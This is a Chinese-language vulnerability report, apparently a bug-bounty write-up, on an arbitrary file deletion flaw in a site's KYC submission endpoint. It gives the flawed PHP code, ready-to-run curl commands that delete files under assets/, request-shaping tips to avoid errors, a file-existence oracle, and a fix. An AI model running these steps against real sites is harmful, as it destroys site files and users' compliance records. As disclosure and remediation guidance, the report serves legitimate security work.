# GCRIG /account/user/kyc-submit → assets/ 任意文件删除

## 1. 前置条件
- 一个已注册并通过邮箱验证的普通用户会话（无需任何特权）：Cookie `gcrig_session=...; XSRF-TOKEN=...`
- 请求可正常到达站点（注意环境代理：**curl 不要加 --noproxy**，python requests 走 env 代理）
- 一个位于 `assets/` 下、且其相对路径「相对于 cwd(/account) 不是文件」的名字。
  最省事的办法：上传一张 1x1 PNG 当头像，从 settings 页拿到 `assets/global/images/<20位随机>.png`。
- POST 间隔 ≥7s；带 `Origin` / `Referer`；**不要**带 `X-Requested-With` 或 `Accept: application/json`。

## 2. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 422 或 JSON 错误体 | 带了 `X-Requested-With`/`Accept: application/json`，或 `_token` 过期（每次提交前重新 GET 取） |
| 500 / 5199B `Server Error` | 提交的值被 `is_file($v)` 命中（相对 cwd=/account 真实存在，如 `../README.md`），在 update 前抛错，不会入库 |
| 200 但目标文件仍在 | 只做了第一次提交（删除发生在下一次提交读取历史 `kyc_credential` 时），或第二次提交的值本身是个文件 |

## 3. 服务端缺陷（源码要点）
```php
// KycController::kycSubmit
if ($user->kyc_credential) {
    foreach (json_decode($user->kyc_credential, true) as $value) {
        self::delete($value);              // ← 每次提交先删历史值
    }
}
foreach ($kycCredential as $k => $v) {
    if (is_file($v)) {                     // ← 仅用 is_file 判断是否上传文件
        $v = self::imageUploadTrait($v);
    }
}
$user->update(['kyc_credential' => json_encode($kycCredential)]);

// trait::delete
protected function delete($path) {
    if (file_exists('assets/' . $path)) {  // ← 拼前缀，无 realpath / 白名单
        @unlink('assets/' . $path);
    }
}
```
关键：`is_file('global/images/x.png')` 相对 cwd(`/account`) 解析不到真实文件（真实位置是 `/account/assets/global/images/x.png`），
所以字符串**原样入库**；而 `delete()` 拼上 `assets/` 后正好命中该文件。两者解析差 = 可控删除任意 `assets/` 路径。

## 4. 复现步骤
```bash
BASE=https://gcrig.com
CK='Cookie: gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>'

# 0) 登录后取 CSRF
TOKEN=$(curl -s -H "$CK" $BASE/account/user/settings \
        | grep -oE 'name="_token" value="[^"]+"' | head -1 | sed 's/.*value="//;s/"//')
```
```bash
# 1) 自造 canary：上传 1x1 PNG 头像，并在 settings 页解析出 assets/global/images/<name>.png
curl -s -H "$CK" -F "_token=$TOKEN" -F 'first_name=Qa' -F 'last_name=Tester' \
     -F 'username=QaTester7809' -F 'gender=male' -F 'email=qa<rand>@example.com' \
     -F 'phone=+85200000000' -F 'country=Hong Kong' -F 'avatar=@canary.png;type=image/png' \
     $BASE/account/user/settings/profile-update >/dev/null

# 基线：匿名可读、记下 md5
curl -s -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' \
     $BASE/account/assets/global/images/<NAME>.png
```
```bash
# 2) 第一次提交：纯字符串（无文件部件）→ 只持久化，不删除
curl -s -H "$CK" -H "Origin: $BASE" -H "Referer: $BASE/account/user/kyc" \
     --data-urlencode "_token=$TOKEN" \
     -d 'kyc_id=2' \
     -d 'kyc_credential[0]=global/images/<NAME>.png' \
     -d 'kyc_credential[1]=QA_TEST_TEXT' \
     $BASE/account/user/kyc-submit | grep -o 'KYC Updated'
# 判据：200 且含 "KYC Updated"；此时 canary 仍 200（阴性对照）
```
```bash
# 3) 第二次提交：任意非文件字符串 → 触发 foreach delete() 删掉第 2 步存下的路径
TOKEN2=$(curl -s -H "$CK" $BASE/account/user/kyc-submit \
         | grep -oE 'name="_token" value="[^"]+"' | head -1 | sed 's/.*value="//;s/"//')
curl -s -H "$CK" -H "Origin: $BASE" -H "Referer: $BASE/account/user/kyc" \
     --data-urlencode "_token=$TOKEN2" -d 'kyc_id=2' \
     -d 'kyc_credential[0]=zz9_random_probe_6381' \
     -d 'kyc_credential[1]=QA_TEST_TEXT2' \
     $BASE/account/user/kyc-submit | grep -o 'KYC Updated'

curl -s -o /dev/null -w 'canary => %{http_code} %{content_type} %{size_download}\n' \
     $BASE/account/assets/global/images/<NAME>.png        # 期望 404 text/html ~5KB
```

## 5. 边界与判据
- **作用域 = `assets/` 前缀之下**，不是全盘删除。`../` 越界会被 `is_file()` 预检挡在入库之前。
- 越界对照（实测）：`kyc_credential[0]=../README.md` → 500 / 5199B `Server Error`；
  随后 `GET /account/README.md` 仍 200 `application/octet-stream` 4047B（未被删除）。
  同理 `kyc_credential[0]=assets/global/images/<真实图>.png` 也 500（`assets/...` 相对 cwd 不存在但 `../` 语义无关；
  要点是「is_file 命中真实文件」的那一分支会抛错，故不要用它）。
- 500 vs 200 的差异同时构成**文件存在性 oracle**：能 500 说明 `cwd/../<value>` 或 `cwd/<value>` 真实存在。
- 阴性对照必须有：同一 `assets/global/images/` 下的另一张图在删除后仍 200，才能排除「整目录 404 / 站点故障」。

## 6. 影响
- 删除站点静态 `css/js/图片` → 页面改版、功能不可用（DoS/篡改观感）。
- 用户头像与 KYC 资料文件名是 20 位随机串，不直接可猜；但一旦从个人页、IDOR 或响应体泄露即可定向删除（KYC 凭证属合规敏感数据，删除=证据灭失）。

## 7. 修复
- `delete()` 内对 `realpath('assets/'.$path)` 做前缀强校验（必须落在 `assets/` 真实根之下），拒绝 `..`、绝对路径、伪协议。
- 不要信任客户端提交的 `kyc_credential` 字符串；只允许删除服务端自己登记过（属于当前用户本次上传）的文件。
- 历史值解析失败/非文件时应跳过而非进入删除路径。
